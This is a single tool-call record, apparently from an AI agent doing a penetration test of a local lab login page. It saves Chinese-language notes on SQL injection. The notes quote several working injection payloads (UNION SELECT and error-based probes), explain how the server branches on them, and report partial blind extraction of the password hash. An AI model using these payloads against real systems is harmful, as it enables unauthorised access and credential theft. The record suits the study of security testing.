# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:32938/index.php 的注入判定语义经对照实验确认：(1) 语法错误 username=admin' AND ( -- - 与表不存在 admin' AND (SELECT 1 FROM nonexistent_tbl_xyz) -- - 均返回 {\"response\":\"username\"}，说明查询失败走 username 分支；(2) x' UNION SELECT 'abc' -- - 返回 {\"response\":\"password\"}，说明单列 UNION 产生 1 行并被当作\"用户存在\"；(3) admin' UNION SELECT 'abc' -- -（原行 + UNION 行 = 2 行）返回 username，说明只有结果集恰好 1 行才进入密码比较分支；(4) 因此早期 admin' 前缀的 UNION 尝试均无效；(5) x' UNION SELECT MD5('pass1234') 配合 password=pass1234 及 x' UNION SELECT 'pass1234' 配合 password=pass1234 均返回 password，说明服务端密码比较既非简单 md5(输入)==列值 也非明文比较，UNION 无法直接绕过，需提取真实 password 值。(6) 未登录访问 dashboard.php 与 upload.php 均 302 → index.php?error=failed_login。password 列已确认长度 32 且全为十六进制字符（REGEXP '^[0-9a-f]+$' 为真），第 1 字符经盲注确定为 '7'。","identifier":"save_injection_semantics","tool_name":"do_http_request"}
```

